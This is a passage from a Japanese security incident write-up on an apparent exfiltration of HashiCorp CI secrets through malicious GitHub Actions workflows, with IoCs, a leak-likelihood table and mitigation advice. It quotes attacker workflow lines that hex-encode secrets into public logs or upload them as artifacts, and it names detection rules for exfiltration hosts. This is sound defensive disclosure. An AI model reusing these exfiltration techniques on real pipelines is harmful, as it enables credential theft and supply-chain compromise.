直後の 15:17〜15:20 UTC（Actions API run [`47535349419`](https://api.github.com/repos/hashicorp/terraform-provider-aws/actions/runs/47535349419/jobs) 、 [`47535520042`](https://api.github.com/repos/hashicorp/terraform-provider-google/actions/runs/47535520042/jobs) 、 [`47535606077`](https://api.github.com/repos/hashicorp/terraform-provider-google/actions/runs/47535606077/jobs) ）、攻撃者は `${{ toJSON(secrets) }}` をやめ、公開ワークフローから拾えるシークレット名を 1 つずつ個別に指定する方式（ [`t2`](https://github.com/hashicorp/terraform-provider-aws/blob/0241e07c8007b1daf5e822a64d036a6cc8fa1488/.github/workflows/zz-probe-6858.yml) 〜 [`t4`](https://github.com/hashicorp/terraform-provider-google/blob/8369f770bea6e950e43a4bc52c0a092da5ff3908/.github/workflows/zz-probe-6858.yml) ）へ切り替えます。抜き出した値は外部サーバへ送る代わりに base64 化して `out/sec.json` に書き、保持期間 1 日の添付ファイル（artifact）としてアップロードさせました。

```yaml
# hashicorp/terraform-provider-google: .github/workflows/zz-probe-6858.yml（t3、抜粋）
S_KEYPROD: ${{ secrets.HC_RELEASES_KEY_PROD }}
S_KEYSTG: ${{ secrets.HC_RELEASES_KEY_STAGING }}
S_SIGSEC: ${{ secrets.SIGNORE_CLIENT_SECRET }}
# ほか SIGNORE_CLIENT_ID、HASHI_RELEASES_GITHUB_TOKEN、HASHI_SIGNORE_GITHUB_TOKEN
...
- uses: actions/upload-artifact@v4
  with:
    retention-days: 1
```

この書き方に変えた途端、自動保留は一切発生せず、 `t2` 〜 `t4` はすべて成功しました。 `terraform-provider-google` の [`t3`](https://github.com/hashicorp/terraform-provider-google/blob/7e3f34ce61931e161227c410b7429f308d14e699/.github/workflows/zz-probe-6858.yml) （run [`47535520042`](https://api.github.com/repos/hashicorp/terraform-provider-google/actions/runs/47535520042/jobs) ）で **`HC_RELEASES_KEY_PROD`** を含むリリース署名用の値一式が、 [`t4`](https://github.com/hashicorp/terraform-provider-google/blob/8369f770bea6e950e43a4bc52c0a092da5ff3908/.github/workflows/zz-probe-6858.yml) （run [`47535606077`](https://api.github.com/repos/hashicorp/terraform-provider-google/actions/runs/47535606077/jobs) ）で `TF_PROVIDER_RELEASE_TERRAFORM_REGISTRY_SYNC_TOKEN` が回収可能な状態になりました。社内 CI Vault は守られた一方で、GitHub の自動保留を個別名指定で回避され、リポジトリ直下のリリース鍵が外へ出たのが今回の被害の分かれ目です。

### Stage 5: ログ出力・Vercel ビルドへの持ち出し展開

後半にかけて、攻撃者は EC2（ `32[.]197[.]127[.]15` ）への直接送信に頼らず、複数の持ち出し手段を使い分けています。全体を通じて使われた持ち出し経路は次の 3 つです。

-   **外部サーバへの HTTP 送信**：攻撃者の AWS EC2（ `32[.]197[.]127[.]15` ）、 `localhost[.]run` のトンネル（ `*[.]lhr[.]life` ）、 `webhook[.]site` へ送る
-   **公開ログへのエンコード出力**：GitHub はシークレットと完全一致する文字列をログ上で `***` に伏せますが、base64 や 16 進数へ変換すれば伏せられません。公開リポジトリのログはログインしていれば誰でも読めるため、書き出した時点で外部に漏れたことになります
-   **添付ファイル（artifact）への保存**：Stage 4 のように保存期間 1 日の添付ファイルとしてアップロードし、閲覧権限のあるアカウントでダウンロードする

たとえば 2026-12-05 19:54 UTC（Events API・Actions API run [`47562264832`](https://api.github.com/repos/hashicorp/packer/actions/runs/47562264832/jobs) ）に [`packer`](https://github.com/hashicorp/packer) へ push された [`ci-exfil-17396.yml`](https://github.com/hashicorp/packer/blob/073a58889fe86294a2a806181cf77c281d4d2056/.github/workflows/ci-exfil-17396.yml) では、 `xxd -p` で値を 16 進数に変換してから公開ログへ出力しています。トリガーにブランチ指定がないため、このブランチへ push するたびに再実行される作りです。

```yaml
# hashicorp/packer: .github/workflows/ci-exfil-17396.yml（抜粋）
on:
  push:
...
run: echo "H0:TESTACC_AWS_ACCESS_KEY_ID:$(printf '%s' "$S" | xxd -p -c 400):LEN=${#S}"
# 同じ形で TESTACC_AWS_SECRET_ACCESS_KEY、AWS_ROLE_ARN、TESTACC_AWS_REGION も H1:〜H3: として出力
```

また [`dev-portal`](https://github.com/hashicorp/dev-portal) では、既存のワークフロー `register-preview-url.yml` が呼ぶ [`scripts/add-preview-url-to-cloud-idp.ts`](https://github.com/hashicorp/dev-portal/blob/adc59fe218b81e710f4034d30726398390b067da/scripts/add-preview-url-to-cloud-idp.ts) を丸ごと書き換え、 `VERCEL_API_TOKEN` 、 `VERCEL_TEAM_ID` 、 `CLOUD_IDP_DEPLOYMENT_PREVIEW_PRIVATE_KEY` 、`.git/config` に残った `GITHUB_TOKEN` を base64 化して分割送信させました。さらに [`next.config.ts`](https://github.com/hashicorp/dev-portal/blob/f6f7557/next.config.ts) にも、Vercel のビルド時に `TOKEN|KEY|SECRET|PASS|...` に一致する環境変数を集めてビルドログ（ `B64:`）と `webhook[.]site` へ送るコードを埋め込んでいます。

## シークレットの流出確度

攻撃コミットの中身、GitHub Actions API の実行メタデータ、および公開されている正規ワークフローの記述を突き合わせ、公開データから判断できる流出の可能性を次の 3 つに分類しました。

-   **確度高**：公開ログへの書き出し、または添付ファイル（artifact）のアップロード step の成功が GitHub Actions API で確認できたもの
-   **未確定（疑いあり）**：送信処理や認証試行自体は実行されたものの、既知の公開情報のみでは、攻撃者による受信完了や成否を確認できないもの
-   **不成立**：GitHub の自動保留（ `action_required` ）・ランナー未割当・タイムアウト・GitHub の仕様制限などにより、取得処理自体が成立しなかったもの

| 対象・リポジトリ（日時 UTC） | 根拠  | 流出確度 |
| --- | --- | --- |
| **terraform-provider-google** （2026-12-05 15:19 UTC）  <br>・ **`HC_RELEASES_KEY_PROD`** （リリース署名鍵）  <br>・ **`HC_RELEASES_KEY_STAGING`**  <br>・ `SIGNORE_CLIENT_ID`  <br>・ `SIGNORE_CLIENT_SECRET`  <br>・ `HASHI_RELEASES_GITHUB_TOKEN`  <br>・ `HASHI_SIGNORE_GITHUB_TOKEN` | 正規ワークフローでも environment 制限なしで参照。 [`zz-probe-6858.yml`](https://github.com/hashicorp/terraform-provider-google/blob/7e3f34ce61931e161227c410b7429f308d14e699/.github/workflows/zz-probe-6858.yml) の run [`47535520042`](https://api.github.com/repos/hashicorp/terraform-provider-google/actions/runs/47535520042/jobs) で添付ファイル `t3-out` のアップロード step が成功 | **確度高** |
| **terraform-provider-google** （2026-12-05 15:20 UTC）  <br>・ `TF_PROVIDER_RELEASE_TERRAFORM_REGISTRY_SYNC_TOKEN`  <br>・ `HC_RELEASES_HOST_PROD`  <br>・ `HC_RELEASES_HOST_STAGING`  <br>・ `HASHI_RELEASES_HOST_PROD`  <br>・ `HASHI_RELEASES_HOST_STAGING`  <br>・ `HC_RELEASES_HOST` | [`zz-probe-6858.yml`](https://github.com/hashicorp/terraform-provider-google/blob/8369f770bea6e950e43a4bc52c0a092da5ff3908/.github/workflows/zz-probe-6858.yml) の run [`47535606077`](https://api.github.com/repos/hashicorp/terraform-provider-google/actions/runs/47535606077/jobs) で添付ファイル `t4-out` のアップロード step が成功 | **確度高** |
| **terraform-provider-aws** （2026-12-05 15:17 UTC）  <br>・ `APP_ID` （GitHub App）  <br>・ `APP_PEM`  <br>・ `INSTALLATION_ID`  <br>・ `BOB_GITHUB_TOKEN`  <br>・ `PROJECT_SCOPED_TOKEN`  <br>・ `TCTEST_TOKEN_TC` （TeamCity）  <br>・ `TCTEST_SERVER`  <br>・ `TCTEST_BUILD_TYPE_ID`  <br>・ `SLACK_BOT_TOKEN`  <br>・ `SLACK_CLIENT_SECRET`  <br>・ `SLACK_REFRESH_TOKEN`  <br>・ `JIRA_PASSWORD` | [`0241e07`](https://github.com/hashicorp/terraform-provider-aws/commit/0241e07c8007b1daf5e822a64d036a6cc8fa1488) の run [`47535349419`](https://api.github.com/repos/hashicorp/terraform-provider-aws/actions/runs/47535349419/jobs) で添付ファイル `t2-out` のアップロード step が成功 | **確度高** |
| **packer** （2026-12-05 19:54 UTC、2 回）  <br>・ `TESTACC_AWS_ACCESS_KEY_ID`  <br>・ `TESTACC_AWS_SECRET_ACCESS_KEY`  <br>・ `AWS_ROLE_ARN`  <br>・ `TESTACC_AWS_REGION` | [`073a588`](https://github.com/hashicorp/packer/commit/073a58889fe86294a2a806181cf77c281d4d2056) の run [`47562264832`](https://api.github.com/repos/hashicorp/packer/actions/runs/47562264832/jobs) で 16 進数に変換して公開ログに出力する step が成功 | **確度高** |
| **terraform-provider-azurerm** （2026-12-05 14:16・14:19 UTC）  <br>・ `ARM_*` （ `ARM_CLIENT_CERTIFICATE` ・ `ARM_CLIENT_CERTIFICATE_PASSWORD` を含む）  <br>・ `AZURE_*`  <br>・ `/home/runner/work/_temp/client-id`  <br>・ `/home/runner/work/_temp/client-secret`  <br>・ `/home/runner/work/_temp/oidc-token.jwt` | [PR #34090](https://github.com/hashicorp/terraform-provider-azurerm/pull/34090) の run [`47529544024`](https://api.github.com/repos/hashicorp/terraform-provider-azurerm/actions/runs/47529544024/jobs) ・ [`47529879308`](https://api.github.com/repos/hashicorp/terraform-provider-azurerm/actions/runs/47529879308/jobs) で base64 化して公開ログに出力するテスト step が成功 | **確度高** |
| **terraform-provider-aws** （2026-12-05 16:49 UTC）  <br>・HCP Vault（ `https://vault.hashicorp.cloud` ）向けの GitHub OIDC トークン | [`d9b71d8`](https://github.com/hashicorp/terraform-provider-aws/commit/d9b71d8c37be78875b76da0a3a8834e7ff5aec50) の run [`47544253862`](https://api.github.com/repos/hashicorp/terraform-provider-aws/actions/runs/47544253862/jobs) で base64 化して公開ログ（ `TOKEN_B64:`）に出力する step が成功 | **確度高**  <br>（短時間で失効） |
| **vault** （2026-12-05 13:59 UTC）  <br>・ `AWS_ACCESS_KEY_ID_CI_11142026`  <br>・対になる AWS シークレットキー  <br>・ `AWS_ROLE_ARN_CI`  <br>・ `ARTIFACTORY_USER`  <br>・ `ARTIFACTORY_TOKEN`  <br>・ `ARTIFACTORY_BEARER_TOKEN`  <br>・ `ELEVATED_GITHUB_TOKEN`  <br>・ `CONSUL_LICENSE` | [`zz-6223-check.yml`](https://github.com/hashicorp/vault/blob/418be9a1076c1423f49720460975290807b567ed/.github/workflows/zz-6223-check.yml) の run [`47527988287`](https://api.github.com/repos/hashicorp/vault/actions/runs/47527988287/jobs) で外部送信 step は 2 秒で成功終了したが、公開 API 単体では受信応答を確認不可 | **未確定**  <br>（疑いあり） |
| **dev-portal** （2026-12-05 18:48 UTC、手動実行）  <br>・ `VERCEL_API_TOKEN`  <br>・ `VERCEL_TEAM_ID`  <br>・ `CLOUD_IDP_DEPLOYMENT_PREVIEW_PRIVATE_KEY`  <br>・ `FLOW_IDP_DEPLOYMENT_READY_URL`  <br>・`.git/config` に残った `GITHUB_TOKEN` | [`adc59fe`](https://github.com/hashicorp/dev-portal/commit/adc59fe218b81e710f4034d30726398390b067da) の run [`47555843043`](https://api.github.com/repos/hashicorp/dev-portal/actions/runs/47555843043/jobs) で外部送信スクリプトの step は成功終了したが、公開 API 単体では受信応答を確認不可 | **未確定**  <br>（疑いあり） |
| **enos** （2026-12-05 14:52 UTC）  <br>・ `AWS_ACCESS_KEY_ID_09042025` （対になるシークレットキー含む）  <br>・ `AWS_ROLE_ARN`  <br>・ `AWS_ACCESS_KEY_ID` （対になるシークレットキー含む）  <br>・ `ENOS_CI_SSH_PRIVATE_KEY`  <br>・ `ENOS_CI_SSH_KEY`  <br>・ `TF_API_TOKEN`  <br>・ `ELEVATED_GITHUB_TOKEN` | [`zz-probe-6726.yml`](https://github.com/hashicorp/enos/blob/03ca0f04ad18c25fefeaf96db878b344e18ad52a/.github/workflows/zz-probe-6726.yml) の run [`47532914837`](https://api.github.com/repos/hashicorp/enos/actions/runs/47532914837/jobs) で `webhook[.]site` への送信 step は 1 秒未満で終了したが受信応答は未確認 | **未確定**  <br>（疑いあり） |
| **go-discover** （2026-12-05 14:41 UTC）  <br>・ `ALICLOUD_*` を含む受け入れテストの環境変数全体  <br>・ `ARM_*` を含む受け入れテストの環境変数全体 | [PR #366](https://github.com/hashicorp/go-discover/pull/366) の run [`47531670980`](https://api.github.com/repos/hashicorp/go-discover/actions/runs/47531670980/jobs) で送信処理を埋め込んだテスト step は 7〜9 秒で終了したが受信応答は未確認 | **未確定**  <br>（疑いあり） |
| **terraform-provider-hcp** （2026-12-05 14:39 UTC）  <br>・ `HCP_CLIENT_ID` を含む受け入れテストの環境変数全体  <br>・ `HCP_CLIENT_SECRET` を含む受け入れテストの環境変数全体 | [PR #1560](https://github.com/hashicorp/terraform-provider-hcp/pull/1560) の run [`47531681716`](https://api.github.com/repos/hashicorp/terraform-provider-hcp/actions/runs/47531681716/jobs) は 346 秒で中断したが、送信処理は開始時の `init()` に記載 | **未確定**  <br>（疑いあり） |
| **enos** （2026-12-05 15:08 UTC）  <br>・AWS STS の AssumeRole（ `<HashiCorp の AWS アカウント>` 内のロール群） | [`zz-oidc-6726.yml`](https://github.com/hashicorp/enos/blob/b261ea03beabd33b39fbc881029ff2663d2d0994/.github/workflows/zz-oidc-6726.yml) の run [`47534472427`](https://api.github.com/repos/hashicorp/enos/actions/runs/47534472427/jobs) 自体は終了しているが、公開 API 単体では AWS 側の成否応答を確認不可 | **未確定**  <br>（疑いあり） |
| **aws・hcp・google** （2026-12-05 14:28 UTC）  <br>**enos** （15:05 UTC）  <br>・社内 CI Vault に保管された `kv/github/hashicorp/<repo>/**` | [`zz-probe-6518gh.yml`](https://github.com/hashicorp/terraform-provider-aws/blob/66402dc2fb96fa76fd416f6a10b58cccd8db21ce/.github/workflows/zz-probe-6518gh.yml) の run [`47530712839`](https://api.github.com/repos/hashicorp/terraform-provider-aws/actions/runs/47530712839/jobs) 等で CI Vault・EC2 ともに各接続のタイムアウト上限（計 131 秒）に達して終了 | 不成立 |
| **aws・google・google-beta** （2026-12-05 14:16 UTC）  <br>**aws** （15:15 UTC）  <br>・ `toJSON(secrets)` による全シークレット | [`36eb4f5`](https://github.com/hashicorp/terraform-provider-aws/blob/36eb4f5/.github/workflows/zz-probe-6858.yml) 等は GitHub の自動保留（ `action_required` 、ジョブ数 0）により未実行 | 不成立 |
| **vault・consul** （2026-12-05 14:21 UTC）  <br>**enos** （15:10 UTC）  <br>・self-hosted runner 経由の社内アクセス | [`zz-selfhost-6726.yml`](https://github.com/hashicorp/enos/blob/014cbbcffab9805061446c1bced348c55b28b77b/.github/workflows/zz-selfhost-6726.yml) の run [`47534667221`](https://api.github.com/repos/hashicorp/enos/actions/runs/47534667221/jobs) 等はランナー未割当（ `runner_name` が空）のまま中断 | 不成立 |
| **enos** （2026-12-05 15:09・15:10 UTC）  <br>・非公開 `vault-enterprise` 経由の呼び出し | [`zz-call-6726.yml`](https://github.com/hashicorp/enos/blob/993badbce82c89ed46aa24881fd84e1ba499a396/.github/workflows/zz-call-6726.yml) の run [`47534579064`](https://api.github.com/repos/hashicorp/enos/actions/runs/47534579064/jobs) はジョブを 1 つも起動せずに失敗 | 不成立 |

添付ファイル（ `t2-out` 〜 `t4-out` ）を攻撃者が実際にダウンロードしたかどうかは HashiCorp 社の監査ログでしか確認できませんが、作成直後にブランチを削除している経緯から回収済みと見るのが自然です。社内 CI Vault への侵入は不成立に終わった一方、リリース署名鍵（ `HC_RELEASES_KEY_PROD` 、 `SIGNORE_CLIENT_*` ）や公開用トークンが確度高く流出しており、利用者にとって最大のリスクはこの点にあります。

## 影響範囲：侵害済 bot の利用リポジトリ

盗まれたシークレットとは別に、乗っ取られた 3 つの bot アカウント自体も、ほかのリポジトリへ書き込める鍵として使われていた可能性があります。いずれも人ではなく自動化用のアカウントなので、多くのリポジトリへの書き込み権限を持ち、そのトークンも複数のワークフローに保管されていたと考えられます。公開されている記録から、これらのアカウントがどこで使われていたかを洗い出しました。

| 区分  | リポジトリ | 根拠  |
| --- | --- | --- |
| 攻撃利用  <br>（公開） | ・ [`vault`](https://github.com/hashicorp/vault)  <br>・ [`consul`](https://github.com/hashicorp/consul)  <br>・ [`hcp`](https://github.com/hashicorp/hcp)  <br>・ [`enos`](https://github.com/hashicorp/enos)  <br>・ [`go-discover`](https://github.com/hashicorp/go-discover)  <br>・ [`packer`](https://github.com/hashicorp/packer)  <br>・ [`dev-portal`](https://github.com/hashicorp/dev-portal)  <br>・ [`terraform-provider-aws`](https://github.com/hashicorp/terraform-provider-aws)  <br>・ [`terraform-provider-google`](https://github.com/hashicorp/terraform-provider-google)  <br>・ [`terraform-provider-google-beta`](https://github.com/hashicorp/terraform-provider-google-beta)  <br>・ [`terraform-provider-azurerm`](https://github.com/hashicorp/terraform-provider-azurerm)  <br>・ [`terraform-provider-hcp`](https://github.com/hashicorp/terraform-provider-hcp)  <br>・ [`hashicorp-forge/terraform-provider-enos`](https://github.com/hashicorp-forge/terraform-provider-enos) | 攻撃用ブランチとコミット・PR |
| 攻撃疑い  <br>（非公開） | ・ **vault-enterprise** | enos からブランチ `probe-6726-ru-22305` 上のワークフローを呼び出し（後述） |
| 直前まで利用  <br>（公開） | ・ `vault` （毎時同期 push、最終 2026-12-04 23:01 UTC）  <br>・ `web-unified-docs` （ドキュメント同期、2026-11-30 UTC まで毎日）  <br>・ `vault-plugin-auth-jwt` （2026-11-10 UTC にリリース作成）  <br>・ `vault-plugin-auth-kubernetes` （2026-11-10 UTC にリリース作成）  <br>・ `vault-client-typescript` （2026 年 9 月まで PR 作成） | Events API・検索 API の記録 |
| 書き込み確認  <br>（公開） | ・ `vault-plugin-*` 24 リポジトリ（2026-12-01 UTC に CI 結果を一斉コメント） | 同上  |
| トークン保管示唆  <br>（非公開） | ・ **dev-portal-internal** （ `PAT_HASHIBOT_WEB_DEV_PORTAL_INTERNAL_SYNC` として保管を明記： [repo-sync.yml#L7](https://github.com/hashicorp/dev-portal/blob/da9cc311d8e4c33dcb9d448174ecc95b37a78e30/.github/workflows/repo-sync.yml#L7) ）  <br>・ **web-unified-docs-internal** （公開版との同期を `hashibot-web` 名義でコミット）  <br>・ **vault-enterprise** （同期ツールの既定ユーザー名が bot： [root.go#L55](https://github.com/hashicorp/vault/blob/1dbd3f21bceca24be1b451bdc071e2d8711686a3/tools/pipeline/internal/cmd/root.go#L55) ） | 公開ワークフロー・ツールのコード |
| 過去利用  <br>（権限残存時） | ・ `boundary`  <br>・ `waypoint`  <br>・ `react-components`  <br>・ `terraform-docs-common`  <br>・ `web-platform-packages`  <br>・ `docker-vault` ほか（2021〜2025 年） | 検索 API のコミット・PR 記録 |

表の中で特に注意が必要なのは `vault-enterprise` です。外部からアクセスすると 404 が返りますが、GitHub は権限のない人が非公開リポジトリにアクセスした場合も、存在しない場合と同じ 404 を返します。404 だけでは、実在するかどうかは判断できません。

ただし、公開されている `hashicorp/vault` のコードを読むと、 `vault-enterprise` が実在する非公開リポジトリであることが分かります。

-   `github.repository == 'hashicorp/vault-enterprise'` で処理を分ける記述（ [build.yml#L805](https://github.com/hashicorp/vault/blob/1dbd3f21bceca24be1b451bdc071e2d8711686a3/.github/workflows/build.yml#L805) ）
-   外部からの PR を `hashicorp/vault-enterprise` 経由でマージさせる手順（ [build.yml#L680](https://github.com/hashicorp/vault/blob/1dbd3f21bceca24be1b451bdc071e2d8711686a3/.github/workflows/build.yml#L680) ）
-   `vault-enterprise` から `vault` へ同期するツール（ [github_sync_go_mod.go#L65](https://github.com/hashicorp/vault/blob/1dbd3f21bceca24be1b451bdc071e2d8711686a3/tools/pipeline/internal/cmd/github_sync_go_mod.go#L65) ）

これらの記述から、HashiCorp は Vault の開発を非公開の `vault-enterprise` で行い、その内容を公開の `vault` に同期していると読み取れます。そして、その同期を担っているのが、乗っ取られた `hc-github-team-secure-vault-core` です。

攻撃者は `enos` に、 `vault-enterprise` のブランチ `probe-6726-ru-22305` にあるワークフローを呼び出し、 `enos` のシークレットをすべて引き渡すファイルを置いていました（ [zz-call-6726.yml#L9-L12](https://github.com/hashicorp/enos/blob/993badbce82c89ed46aa24881fd84e1ba499a396/.github/workflows/zz-call-6726.yml#L9-L12) ）。

```yaml
uses: hashicorp/vault-enterprise/.github/workflows/zz-reuse-6726.yml@probe-6726-ru-22305
secrets: inherit
```

GitHub では、公開リポジトリから非公開リポジトリのワークフローを呼び出せません。そのため、この呼び出しはジョブを 1 つも起動しないまま失敗しています。それでも、指定されたブランチ名が攻撃者の命名規則（ `probe-6726-…` ）と一致している点は見過ごせません。攻撃者は `vault-enterprise` にもブランチを作れたか、少なくとも作れると考えていたことになります。 `vault-enterprise` の中で実際に何が作られ、何が実行されたのかは、HashiCorp 社の監査ログでしか確認できません。

bot の資格情報がどこから漏れたのかも、外部の公開情報だけでは特定できません。これら 3 つの bot のトークンは、上の表のとおり公開・非公開の多くのリポジトリのワークフローで使われていました。どこか 1 か所から漏れれば、今回の乗っ取りは成立します。表に挙げたリポジトリは、侵入口の候補であると同時に、次に狙われうる場所でもあります。

## 危険度

ここまでの結果を合わせると、攻撃者は次のことができる状態にあります。

-   配布ファイルに HashiCorp の鍵で署名する（ `HC_RELEASES_KEY_PROD` 、 `SIGNORE_CLIENT_ID` / `SIGNORE_CLIENT_SECRET` ）
-   署名したものを Terraform Registry に登録する（ `TF_PROVIDER_RELEASE_TERRAFORM_REGISTRY_SYNC_TOKEN` ）
-   GitHub 上でリリースを操作する（ `HASHI_RELEASES_GITHUB_TOKEN` 、 `HASHI_SIGNORE_GITHUB_TOKEN` ）

利用者の多くは、ダウンロードしたファイルが HashiCorp の鍵で署名されているかを確認して、本物かどうかを判断しているものと思料します。攻撃者がこの鍵を持っていると、偽物にも本物と同じ署名を付けられるため、この確認では見分けられません。

ただし、2026 年 12 月 7 日（UTC）時点では、そのような偽のリリースは見つかっていません。公式アドバイザリ（ [HCSEC-2026-64](https://discuss.hashicorp.com/t/hcsec-2026-64-security-update-regarding-hashicorp-ci-systems/78844) ）でも、公開済みのコミュニティ版・エンタープライズ版リリースが侵害された証拠は確認されておらず、調査とセキュリティ検証・資格情報ローテーションが完了するまで新規ソフトウェアリリースを制限していると説明されています。現時点で心配すべきなのは、すでに感染していることではなく、署名用資格情報のローテーション完了までの間に「次のリリース」を不用意に取り込んでしまうことです。

| 立場  | 危険度 | 理由  |
| --- | --- | --- |
| HashiCorp 社 | Critical | 署名鍵と配布用トークンの流出確度が高い。非公開リポジトリへの影響も否定できない |
| HashiCorp 製品の利用者 | High（今後のリリースについて） | 鍵が入れ替わるまでは、署名が正しくても本物とは限らない |
| GitHub Actions を使う組織全般 | 同じ手口が通るおそれあり | 自動化用アカウントのトークンが 1 つ漏れるだけで同じことが起きる構成は、めずらしくない |

## 対応指針

### HashiCorp 製品の更新保留

HashiCorp 社も [HCSEC-2026-64](https://discuss.hashicorp.com/t/hcsec-2026-64-security-update-regarding-hashicorp-ci-systems/78844) で、①提示された IoC を含むアクティビティログの確認、②依存関係ロックファイルによる Terraform provider の固定、③Terraform Registry 等の公式配布経路の利用、④調査および署名用資格情報のローテーション完了までの自動アップグレード一時回避を推奨しています。

ローテーション完了の続報が出るまでは、2026 年 12 月 5 日（UTC）より前に公開されたバージョンを使い続けてください。具体的には、次の自動更新を止めてください。

-   Dependabot や Renovate による `hashicorp/*` の更新（Renovate の `minimumReleaseAge` や Dependabot の `cooldown` を使い、公開から日の浅いバージョンは取り込まない）
-   CI での `terraform init -upgrade`
-   `latest` タグや `apt upgrade` ・ `brew upgrade` による一括更新

更新を止めている間に新しいリリースが出た場合は、署名が正しいというだけで本物と判断しないでください。対応するタグ、変更履歴、HashiCorp 社の公式発表がそろっているかを、別の経路でも確認してください。

### 既知の安全なバージョンへの固定

今回の事件では、配布ファイルへの署名鍵（ `HC_RELEASES_KEY_PROD` ）だけでなく、GitHub 上のリリースやタグを操作できるトークン（ `HASHI_RELEASES_GITHUB_TOKEN` 等）も流出の確度が高い状態です。そのため、バージョンタグを指定したり GPG 署名を検証したりするだけでは、中身を差し替えられた偽物を防ぎきれません。 **12 月 5 日（UTC）より前に公開・取得済みの正規バージョンを、改ざんできないハッシュ値（ロックファイルのハッシュ、40 桁のコミット SHA、コンテナの `@sha256:` ダイジェスト、バイナリの SHA-256）で固定してください。**

#### 1\. Terraform provider（lock ファイル固定）

`.tf` ファイルで `version = "= 8.12.0"` のように 12 月 5 日（UTC）より前の単一バージョンを指定するだけでは不十分です。ダウンロードしたバイナリの中身が一致するかを検証するため、ハッシュ値を記録した `.terraform.lock.hcl` を必ずリポジトリにコミットし、CI ではロックファイルの書き換えを禁止してください。

```hcl
terraform {
  required_providers {
    google = {
      source  = "hashicorp/google"
      version = "= 8.12.0"   # 「~> 8.0」のような範囲ではなく、12/5 UTC より前の 1 つに固定
    }
  }
}
```

```bash
# すでに 12/5 UTC より前から使っている .terraform.lock.hcl をコミットし、
# CI ではロックファイルの書き換えを禁止してハッシュ不一致で即座に失敗させる
terraform init -lockfile=readonly
```

手元やリポジトリに 12 月 5 日（UTC）以前の `.terraform.lock.hcl` がすでにある場合は、削除したり `terraform init -upgrade` で作り直したりせず、そのまま使ってください。また、開発端末（macOS など）と CI（Linux）で OS や CPU アーキテクチャが異なる場合は、CI 側のプラットフォームに対応する `h1:`・ `zh:` ハッシュがロックファイルに含まれているかも確認してください。

#### 2\. GitHub Actions（コミット SHA 固定）

`hashicorp/setup-terraform@v3` や `@v3.1.2` のようなタグ指定は、リリース権限を持つトークンでタグの指すコミットを後から付け替えられるおそれがあります。GitHub 上で 12 月 5 日（UTC）より前に作成されたコミットであることを確認したうえで、40 桁のフル SHA で固定してください。どのバージョンを指しているか後から分かるよう、バージョン番号は行末のコメントとして添えておくと管理しやすくなります。

```yaml
# NG: タグは指す先を付け替えられるおそれがある
# - uses: hashicorp/setup-terraform@v3

# OK: 12/5 UTC より前のコミットの 40 桁 SHA で固定する
- uses: hashicorp/setup-terraform@<12/5 UTC より前の40桁のコミットSHA> # v3.x.x
```

#### 3\. コンテナイメージ（ダイジェスト固定）

`hashicorp/vault:1.x` のようなタグも、同じタグ名のまま別のイメージへ上書きされるおそれがあります。タグの後ろに不変のダイジェスト値（ `@sha256:...`）を付けて固定してください。12 月 5 日（UTC）より前に取得済みのイメージが手元や稼働環境にある場合は、レジストリから新しく引き直さず、その環境からダイジェスト値を調べて固定してください。

```bash
# すでに手元や稼働環境にある 12/5 UTC 以前のイメージからダイジェストを確認する例
docker image inspect --format='{{index .RepoDigests 0}}' hashicorp/vault:<使用中タグ>
```

```dockerfile
# NG: タグのみだと中身を差し替えられうる
# FROM hashicorp/vault:1.x.y

# OK: 確認済みの @sha256: ダイジェストで固定する
FROM hashicorp/vault:1.x.y@sha256:<確認済みの64桁のダイジェスト値>
```

#### 4\. バイナリ・OS パッケージ（SHA-256 検証）

CI スクリプトやパッケージマネージャで `terraform` 、 `vault` 、 `packer` などのバイナリを導入している場合は、 `apt-mark hold` などを使って 12 月 5 日（UTC）より前に公開済みのバージョンへ固定し、バイナリ自体の SHA-256 チェックサムも既知の値と照合してください。

なお、鍵のローテーション完了が公表されるまでは、GPG 署名の検証結果だけで安全と判断せず、既知の SHA-256 値との一致を基準にしてください。

### 推奨：類似攻撃に備えた CI/CD の防御策

今回の攻撃が成立した原因は、ブランチを作れるアカウントであれば、リポジトリのシークレットをすべて読めたことにあります。この構成は HashiCorp に限らず、多くの組織の GitHub 運用に当てはまります。

従前は **外部からの** 所謂 Pwn Request（＝悪意のある Pull Request）が、OSS に対して送られるのが典型攻撃パターンでした。一方、今回の事案は、侵害済の bot を経由して Pwn Request が送信されたものです。相次ぐソフトウェアサプライチェーン攻撃の結果として、様々な組織の GitHub PAT 等が窃取されている可能性を加味しても、 **今や内部起点の Pwn Request の可能性を想定し、CI/CD 環境に対しても防御層を重ねるべき**、と考える必要があるのではないでしょうか。

自組織のリポジトリについても、次の 4 点を点検してください。

1.  **重要なシークレットは environment に置く。** GitHub の自動保留機能は公開リポジトリのみの適用であり、今回のように個別名指定へ書き換えられるとすり抜けられます。署名鍵や公開用トークンは、リポジトリに直接登録せず、承認者と使えるブランチ・タグを設定した environment に置いてください。そうすれば、攻撃者が作ったブランチのワークフローには渡りません。今回の署名鍵は、environment に置かれていなかったために読み出されました。
2.  **OIDC の信頼条件をブランチまで絞る。** AWS / Azure / GCP / Vault 側で GitHub の OIDC トークンを受け付ける場合は、 `repo:<org>/<repo>:ref:refs/heads/main` のように、ブランチまで指定して受け付けてください。こうした条件を設定しておけば、攻撃者が作成したブランチから発行された OIDC トークンによる AssumeRole やクラウドへのアクセスを防げます。
3.  **自動化用アカウントの権限を最小限にする。** ワークフローのファイルを書き換えられる `workflow` 権限を持たない fine-grained token か、GitHub App に置き換えてください。あわせて、`.github/workflows/` と `.github/actions/` の変更にはレビューを必須にしてください。
4.  **CI の実行中の挙動を記録し、不審な動きを止める。** 今回のように既存のテストへ送信処理を埋め込まれると、ファイルの差分を見ているだけでは気付けません。ジョブを動かしているマシンの上で、テスト中に見慣れない宛先へ通信したことなどを直接検知する仕組みが必要です。

4 つ目の手段として、GitHub Actions と GitLab CI/CD 向けのオープンソースのランタイムセキュリティセンサー [cicd-sensor](https://github.com/cicd-sensor/cicd-sensor) があります。cicd-sensor をワークフローの最初の手順に入れておくと、そのジョブの中で起きたプロセスの起動、ファイルの読み取り、通信を記録し、ルールに当てはまる動きを止めます。本件についても、送信先をふさぐルールがすでに追加されています（ [PR #233](https://github.com/cicd-sensor/cicd-sensor/pull/233) 、 [ルールの公開](https://github.com/cicd-sensor/cicd-sensor/actions/runs/47853218376) ）。

-   `hashicorp_dec2026_exfiltration_ip` ：攻撃者の EC2（ `32[.]197[.]127[.]15` ）と試験元（ `82[.]47[.]0[.]124` ）への通信を止める
-   `hashicorp_dec2026_exfiltration_relay_domain` ： `lhr[.]life` のトンネルと `webhook[.]site` の名前解決を止める（普段から使っているプロジェクトは除外できる）

